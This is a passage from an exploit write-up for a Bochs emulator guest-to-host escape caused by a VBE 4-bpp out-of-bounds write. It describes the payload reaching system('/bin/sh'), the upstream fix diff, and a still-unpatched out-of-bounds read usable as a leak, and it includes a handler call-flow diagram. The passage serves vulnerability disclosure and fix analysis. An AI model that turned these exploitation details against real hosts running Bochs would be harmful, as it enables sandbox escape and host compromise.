8. **Bochs runs as a normal user, un-sandboxed.** The whole point: `system("/bin/sh")` executes as the host user running Bochs. Here that's `ubuntu` on a lab VM. No privilege boundary beyond the emulator's own.

9. **No persistence, no stealth.** After the payload, Bochs segfaults (the post-`system` tail lands in the borrowed libc fragment, which has no clean return path — the marker already exists, so the crash is cosmetic). If persistence were wanted, the payload could `exit()` the shell and the crash still only kills Bochs — but the current code doesn't bother.

### 9.2 Convenience harness (delivery only — *not* part of the attack)

Everything below makes the PoC easy to boot and to observe. None of it simulates the vulnerability, pre-loads anything into the host process, or weakens the host:

- **A minimal 32-bit Linux kernel (~3.6 MB) + initramfs + GRUB ISO.** The exploit is `/init` in the initramfs; the kernel just boots it and provides the Linux APIs (`iopl`, `/dev/mem`). Any way of getting the same code executing in a guest would do.
- **`cpu: ips=50000000` in `bochsrc.txt`.** Bochs' default instruction rate would make the guest kernel boot ~300× slower; this is pure speed. The escape itself is a handful of instructions.
- **A serial console (`com1: mode=file`) + `console=ttyS0`.** Purely so the escape is visible in a log. The escape works with the screen too.

### 9.3 What the current exploit does *not* use

- **No `da_handler` fake-TLB route.** The source-verified fallback (`getHostMemAddr` → `da_handler` → direct host-pointer mapping → arbitrary host R/W) exists, but the `write_handler` route reaches code execution in one trigger, so the TLB route was never needed.
- **No leak primitive.** With ASLR off, none is needed.
- **No read primitive in the exploit itself.** The 4-bpp read path also overflows (see §10) — a read-window leak exists even after the fix — but the current exploit doesn't rely on it.

---

## 10. Fix & Its Exact Scope

- **Bug:** Bochs VBE 4-bpp planar path computes `offset = (addr & 0x1FFFF) + ext_offset` and indexes `s.memory[offset<<2 .. +3]` with no bound against `memsize`. Bank validation accepts 63 because the 4-bpp bank count is `256 >> 2 = 64` — but nothing re-checks the resulting offset.
- **Fix:** upstream commit `b771a3dc1a52` adds a bounds check **in `mem_write` only**:

```diff
  offset += s.ext_offset;
+ if (((offset << 2) + 3) >= s.memsize) {
+   return; // out of bounds
+ }
```

- **Scope caveat — the read path is still OOB.** The fix covers only the *write* path. `mem_read()` still does `offset += s.ext_offset` and then latches `s.memory[(offset<<2) + p]` with no bound against `memsize`. So **after the fix, a guest can still read ~256 KB past `VRAM_end`** (a guest→host information-leak primitive). The upstream fix stops the write (and thus the code-execution route described here), but the OOB *read* remains in `b771a3dc1a52`'s successor trees. Any follow-up exploit targeting the read path only needs a leak-compatible strategy.
- **Severity framing:** Bochs is a research/education tool, not a security boundary; but any software *using* Bochs as an untrusted-guest sandbox (fuzzing, malware analysis, "bare-metal-in-VM" claims) inherits this as a guest→host escape.

---

## 11. References & Appendix

- Issue: [Bochs #767](https://github.com/bochs-emu/Bochs/issues/767) — VBE 4-bpp planar mode buffer overflow
- Fix commit: `b771a3dc1a52`; vulnerable parent: `1acc7f49c716`
- Relevant sources: `iodev/display/vgacore.cc` (`bx_vgacore_c::mem_write`, `mem_read`), `iodev/display/vga.cc` (bank validation), `memory/memory-bochs.h` (`struct memory_handler_struct`), `memory/misc_mem.cc` (`getHostMemAddr`, handlers-array init), `memory/memory.cc` (`writePhysicalPage`)
- Handler call-site register convention (from disassembly of `BX_MEM_C::writePhysicalPage`): `rdi = a20addr, rsi = len, rdx = rbx = data, rcx = param, r14 = node, rax = write_handler`

### The handler walk, in one picture

```
guest write to phys P
   └─ TLB hit?  (P in plain-RAM region, da_handler=0 elsewhere -> no)
   └─ writePhysicalPage(cpu, P, len, data)
        └─ node = memory_handlers[P >> 20]        <-- we control [0xF00]
        └─ if (begin <= P <= end && write_handler)
             write_handler(P, len, data, node->param)
                │   rdi=P  rsi=len  rdx=rbx=data  rcx=param  r14=node
                ▼
             mov rdi, rbx            ; rdi -> "/bin/sh"
             call [r14 + 0x60]       ; -> call [r14 + 0x28]
                                        -> system("/bin/sh")   [rsp ≡ 8 mod 16]
```

*Build environment for the PoC: Ubuntu 24.04 VM, gcc `-O2` for the Bochs build, gdb for instrumentation, `setarch -R` for deterministic addresses. The marker and `id` output were produced by the real unmodified Bochs binary — no debugger attached, no harness, no simulation.*
